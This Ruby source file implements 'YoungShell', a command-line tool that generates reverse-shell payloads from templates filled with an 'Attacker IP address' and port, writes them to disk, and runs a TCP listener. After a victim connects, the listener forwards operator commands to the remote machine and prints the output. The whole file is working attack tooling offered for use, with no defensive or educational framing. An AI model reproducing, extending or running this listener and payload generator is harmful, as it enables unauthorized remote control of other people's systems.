#!/usr/bin/env ruby
# frozen_string_literal: true

require "optparse"
require "socket"
require "fileutils"
require "securerandom"
require_relative "templates"

module UI
  COLOR = $stdout.tty?
  def self.c(code, text)
    COLOR ? "\e[#{code}m#{text}\e[0m" : text
  end

  def self.banner(path)
    return unless File.exist?(path)

    content = File.read(path, encoding: "UTF-8").rstrip
    puts c("1;92", content)
    puts ""
  end

  def self.session(version:, mode:, ip:, port:, platform:, output:)
    puts
    puts "  #{c("1;92", "YoungShell")} #{c("90", "v#{version}")}  #{c("90", "·")}  #{c("1;96", mode.upcase)}"
    puts "  #{c("90", "├─")} #{c("97", "IP Adress ->")} #{c("93", "#{ip}:#{port}")}"
    puts "  #{c("90", "├─")} #{c("97", "Platform  ->")} #{c("95", platform)}"
    puts "  #{c("90", "└─")} #{c("97", "Output    ->")} #{c("94", File.expand_path(output))}"
    puts
  end

  def self.print_line(msg = "")
    puts msg
  end

  def self.print_status(msg)
    puts "  #{c("1;94", "[*]") } #{c("97", msg)}"
  end

  def self.print_good(msg)
    puts "  #{c("1;92", "[+]")} #{c("97", msg)}"
  end

  def self.print_warning(msg)
    puts "  #{c("1;93", "[!]")} #{c("97", msg)}"
  end

  def self.print_error(msg)
    warn "  #{c("1;91", "[-]") } #{c("97", msg)}"
  end

  def self.step(tag, color, msg)
    puts "  #{c(color, "[#{tag}]")} #{c("97", msg)}"
  end
end

class YoungShell
  VERSION = "1.0.0"

  def initialize(ip:, port:, platform:, output:)
    @ip = ip
    @port = port
    @platform = platform.to_sym
    @output = output
  end

  def generate
    tpl = YoungShellTemplates.fetch(@platform)

    FileUtils.mkdir_p(@output)
    path = File.join(@output, "youngshell-#{@platform}-#{SecureRandom.hex(4)}#{tpl[:ext]}")
    body = tpl[:content].gsub("__IP__", @ip).gsub("__PORT__", @port.to_s)

    File.write(path, body, mode: "wx")
    UI.print_good("Created  #{UI.c("96", path)}")
  end

  def listen
    server = TCPServer.new(@ip, @port)
    server.do_not_reverse_lookup = true
    UI.print_status("Listening on #{@ip}:#{@port}...")

    client = server.accept
    client.do_not_reverse_lookup = true
    UI.print_good("Connected from #{client.peeraddr[3]}:#{client.peeraddr[1]}")
    puts c_divider

    out_mutex = Mutex.new
    prompt = "#{UI.c("1;96", "youngshell")}#{UI.c("90", ">")} "

    print_prompt = lambda do
      out_mutex.synchronize do
        $stdout.print(prompt)
        $stdout.flush
      end
    end

    reader = Thread.new do
      loop do
        chunk = client.readpartial(4096)
        out_mutex.synchronize do
          $stdout.print("\r\e[2K") if $stdout.tty?
          $stdout.write(chunk)
          $stdout.write("\n") unless chunk.end_with?("\n")
          $stdout.print(prompt)
          $stdout.flush
        end
      end
    rescue EOFError, Errno::ECONNRESET, IOError
      out_mutex.synchronize do
        puts
        UI.print_warning("Disconnected")
      end
      break
    end

    print_prompt.call

    while (line = $stdin.gets)
      cmd = line.strip
      next print_prompt.call if cmd.empty?

      if cmd == "clear"
        out_mutex.synchronize { $stdout.print("\e[2J\e[H") }
        print_prompt.call
        next
      end

      client.write(line)
      client.flush
    end
  rescue Errno::EPIPE, IOError
    puts
    UI.print_warning("Connection closed while sending")
  ensure
    reader&.kill
    client&.close
    server&.close
  end

  private
  def c_divider
    UI.c("90", "  " + ("─" * 68))
  end
end

options = { ip: "127.0.0.1", port: 4444, platform: "python", output: "output", listen: false }
UI.banner("banner.txt")

OptionParser.new do |opts|
  opts.banner = "Usage: ruby #{File.basename($PROGRAM_NAME)} [options]"
  opts.on("-i", "--ip IP", "Attacker IP address") { |v| options[:ip] = v }
  opts.on("-P", "--port PORT", Integer, "Port to listen on") { |v| options[:port] = v }
  opts.on("-p", "--platform PLAT", "Platform to use (default: python)") { |v| options[:platform] = v }
  opts.on("-o", "--output DIR", "Output directory") { |v| options[:output] = v }
  opts.on("-l", "--listen", "Generate file and start listener") { options[:listen] = true }
  opts.on("--list", "List platforms") do
    platforms = YoungShellTemplates::ITEMS.keys.map(&:to_s).join(", ")
    UI.print_status <<~EOF
  Available platforms: #{platforms}
  EOF
    exit 0
  end
  opts.on("-h", "--help", "Help") do
    puts opts
    exit 0
  end
end.parse!

mode = options[:listen] ? "generate+listen" : "generate"
UI.session(
  version: YoungShell::VERSION,
  mode: mode,
  ip: options[:ip],
  port: options[:port],
  platform: options[:platform],
  output: options[:output]
)

app = YoungShell.new(
  ip: options[:ip],
  port: options[:port],
  platform: options[:platform],
  output: options[:output]
)

begin
  app.generate
  app.listen if options[:listen]
rescue StandardError => error
  UI.print_error(error.message)
  exit 1
rescue Interrupt
  puts
  UI.print_warning("Terminated")
end
